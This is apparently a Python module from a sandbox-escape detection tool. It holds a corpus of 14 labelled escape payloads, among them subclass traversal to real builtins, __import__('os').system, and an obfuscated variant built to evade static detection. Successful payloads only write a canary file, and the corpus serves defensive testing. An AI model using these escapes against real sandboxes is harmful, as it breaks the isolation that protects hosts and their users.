"""Attributed corpus of sandbox-escape payloads.

Each :class:`Payload` is a small Python snippet seeded from the public escape
catalogs referenced in the task (pyjailbreaker, python_sandbox_escapes) and
attributed to a technique id from :mod:`sandbox_escape_finder.techniques`.

Payloads that are *capable* of a real escape attempt to write a canary file to
prove it. The literal placeholder ``__CANARY_PATH__`` is substituted by the
dynamic prober with the repr of a throwaway path before execution, so a
successful escape produces an observable, oracle-checkable side effect without
the payload ever being handed a real system path by legitimate means.

This corpus deliberately includes:

* payloads that only *inspect* internals (no file write) — flagged statically
  but produce no out-of-sandbox effect (false positives w.r.t. a given sandbox),
* a benign control payload (should be neither flagged nor escape),
* an obfuscated payload that builds a dunder name at runtime to evade static
  detection (a deliberate false negative for the analyzer).
"""

from __future__ import annotations

from dataclasses import dataclass
from typing import List, Optional

CANARY_PLACEHOLDER = "__CANARY_PATH__"


@dataclass(frozen=True)
class Payload:
    """A single escape-attempt snippet.

    Attributes:
        id: stable identifier for the payload.
        technique: attributed technique id, or ``None`` for a benign control.
        description: what the payload attempts.
        code: the Python source; may contain ``__CANARY_PATH__``.
        expects_escape_unsafe: our expectation of whether it escapes a
            *misconfigured* (unsafe-getattr) sandbox — used only for
            documentation and the FP/FN discussion, never to decide the oracle.
    """

    id: str
    technique: Optional[str]
    description: str
    code: str
    expects_escape_unsafe: bool = False


_WRITE_VIA_SUBCLASSES = """
canary = __CANARY_PATH__
for cls in ().__class__.__bases__[0].__subclasses__():
    if cls.__name__ == '_wrap_close':
        g = cls.__init__.__globals__
        g['__builtins__']['open'](canary, 'w').write('escaped-via-subclasses')
        break
"""

_LIST_SUBCLASSES_ONLY = """
names = [c.__name__ for c in ().__class__.__bases__[0].__subclasses__()]
"""

_GLOBALS_PROBE = """
fn = (lambda: 0)
g = fn.__globals__
leak = g.get('__builtins__')
"""

_BUILTINS_RESTORE = """
canary = __CANARY_PATH__
osmod = __import__('os')
open(canary, 'w').write('escaped-via-import-builtin')
"""

_IMPORT_OS = """
import os
os.getcwd()
"""

_FROM_IMPORT = """
from os import getcwd
getcwd()
"""

_DUNDER_IMPORT_SYSTEM = """
canary = __CANARY_PATH__
__import__('os').system('echo hi > ' + canary)
"""

_FORMAT_ATTR = """
leak = "{0.__class__.__bases__}".format(())
"""

_FRAME_INTROSPECT = """
def gen():
    yield
leak = gen().gi_frame.f_globals
"""

_GETATTR_DYNAMIC = """
cls = getattr((), '__class__')
bases = getattr(cls, '__bases__')
"""

_BENIGN = """
result = sum(range(10))
"""

_OBFUSCATED_DUNDER = """
canary = __CANARY_PATH__
t = ()
cls = getattr(t, '__cla' + 'ss__')
base = getattr(cls, '__ba' + 'ses__')[0]
subs = getattr(base, '__subcla' + 'sses__')()
for c in subs:
    if getattr(c, '__na' + 'me__') == '_wrap_close':
        g = getattr(getattr(c, '__in' + 'it__'), '__glo' + 'bals__')
        g['__builtins__']['open'](canary, 'w').write('escaped-obfuscated')
        break
"""

_OS_WRITE_IMPORT = """
import os
canary = __CANARY_PATH__
fd = os.open(canary, os.O_CREAT | os.O_WRONLY)
os.write(fd, b'escaped-via-os')
os.close(fd)
"""

_OPEN_WRITE = """
canary = __CANARY_PATH__
open(canary, 'w').write('escaped-via-open-builtin')
"""


_CORPUS: List[Payload] = [
    Payload(
        id="subclasses_wrap_close_write",
        technique="subclasses_traversal",
        description="Traverse object.__subclasses__() to os._wrap_close, reach real builtins, write canary.",
        code=_WRITE_VIA_SUBCLASSES,
        expects_escape_unsafe=True,
    ),
    Payload(
        id="subclasses_list_only",
        technique="subclasses_traversal",
        description="List all subclasses of object but take no further action (inspection only).",
        code=_LIST_SUBCLASSES_ONLY,
        expects_escape_unsafe=False,
    ),
    Payload(
        id="globals_probe",
        technique="globals_access",
        description="Read a sandbox-defined function's __globals__ (restricted, so no real builtins).",
        code=_GLOBALS_PROBE,
        expects_escape_unsafe=False,
    ),
    Payload(
        id="builtins_import_write",
        technique="builtins_restoration",
        description="Use __import__ and open to write a canary (works only if builtins are unrestricted).",
        code=_BUILTINS_RESTORE,
        expects_escape_unsafe=True,
    ),
    Payload(
        id="import_os",
        technique="import_call",
        description="Plain `import os`.",
        code=_IMPORT_OS,
        expects_escape_unsafe=False,
    ),
    Payload(
        id="from_import_os",
        technique="import_call",
        description="`from os import getcwd`.",
        code=_FROM_IMPORT,
        expects_escape_unsafe=False,
    ),
    Payload(
        id="dunder_import_system",
        technique="builtins_restoration",
        description="__import__('os').system(...) writing a canary via the shell.",
        code=_DUNDER_IMPORT_SYSTEM,
        expects_escape_unsafe=True,
    ),
    Payload(
        id="format_attribute_access",
        technique="format_attribute_access",
        description="str.format field reaches __class__/__bases__ inside a string literal.",
        code=_FORMAT_ATTR,
        expects_escape_unsafe=False,
    ),
    Payload(
        id="frame_introspection",
        technique="frame_introspection",
        description="Generator gi_frame.f_globals to read the surrounding namespace.",
        code=_FRAME_INTROSPECT,
        expects_escape_unsafe=False,
    ),
    Payload(
        id="getattr_dynamic_dunder",
        technique="subclasses_traversal",
        description="getattr() with constant dunder strings (statically detectable).",
        code=_GETATTR_DYNAMIC,
        expects_escape_unsafe=False,
    ),
    Payload(
        id="benign_control",
        technique=None,
        description="Harmless arithmetic; should be neither flagged nor escape.",
        code=_BENIGN,
        expects_escape_unsafe=False,
    ),
    Payload(
        id="obfuscated_dunder_getattr",
        technique="subclasses_traversal",
        description="Build dunder names from string pieces + getattr to evade static AND the compile-time dunder guard; writes canary.",
        code=_OBFUSCATED_DUNDER,
        expects_escape_unsafe=True,
    ),
    Payload(
        id="os_write_import",
        technique="import_call",
        description="import os then os.open/os.write a canary (escapes only if imports are enabled).",
        code=_OS_WRITE_IMPORT,
        expects_escape_unsafe=True,
    ),
    Payload(
        id="open_write",
        technique="dangerous_builtin_call",
        description="Call the open() builtin to write a canary (escapes only if builtins are unrestricted).",
        code=_OPEN_WRITE,
        expects_escape_unsafe=True,
    ),
]


def default_corpus() -> List[Payload]:
    """Return a copy of the built-in payload corpus (14 payloads)."""
    return list(_CORPUS)
